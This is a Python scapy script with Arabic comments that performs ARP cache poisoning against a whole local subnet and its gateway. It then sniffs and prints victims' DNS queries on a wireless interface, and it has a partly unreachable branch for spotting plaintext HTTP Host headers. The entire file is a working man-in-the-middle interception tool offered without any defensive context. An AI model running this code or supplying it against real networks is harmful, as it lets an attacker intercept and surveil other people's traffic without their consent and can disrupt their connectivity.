import logging
import time
from scapy.all import ARP, send, sniff, Raw
from scapy.layers.dns import DNS ,DNSQR , IP
import threading
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)

def arp_spoof(target_ip,spoof_ip):
    packet = ARP(op=2,pdst=target_ip,hwdst='ff:ff:ff:ff:ff:ff',psrc=spoof_ip)
    send(packet,verbose=False)

def dns_packet(packet):
    # الجزء الأول: صيد طلبات المواقع (DNS)
    if packet.haslayer(DNS) and packet.getlayer(DNS).qr == 0:
        try:
            ip_src = packet[IP].src
            dns_query = packet[DNSQR].qname.decode()
            print(f"[DNS Query] From {ip_src}: Looking for {dns_query}")
        except:
            pass

    # الجزء الثاني: صيد بيانات المواقع غير المشفرة (HTTP)
    # هون بنشوف إذا الحزمة فيها بيانات نصية (Raw) لطلبات تصفح
    elif packet.haslayer(Raw):
        try:
            load = packet[Raw].load.decode()
            if "Host:" in load: # إذا الحزمة فيها اسم موقع
                print(f"[HTTP Traffic] Host found in packet!")
        except:
            pass
def start_arp(target_ip,getway_ip):
    while True:
        arp_spoof(target_ip,getway_ip)
        arp_spoof(getway_ip,target_ip)
        time.sleep(2)

target_ip = "192.168.0.0/24"
getway_ip = "192.168.0.1"

threading.Thread(target=start_arp,args=(target_ip,getway_ip),daemon=True).start()

print("[+] Network Traffic : 2025")
print("-"*40)
print(f"{'IP Address':<15} \t {'DNS Query':<30}")
sniff(iface="wlan0", filter="udp port 53", prn=dns_packet, store=0)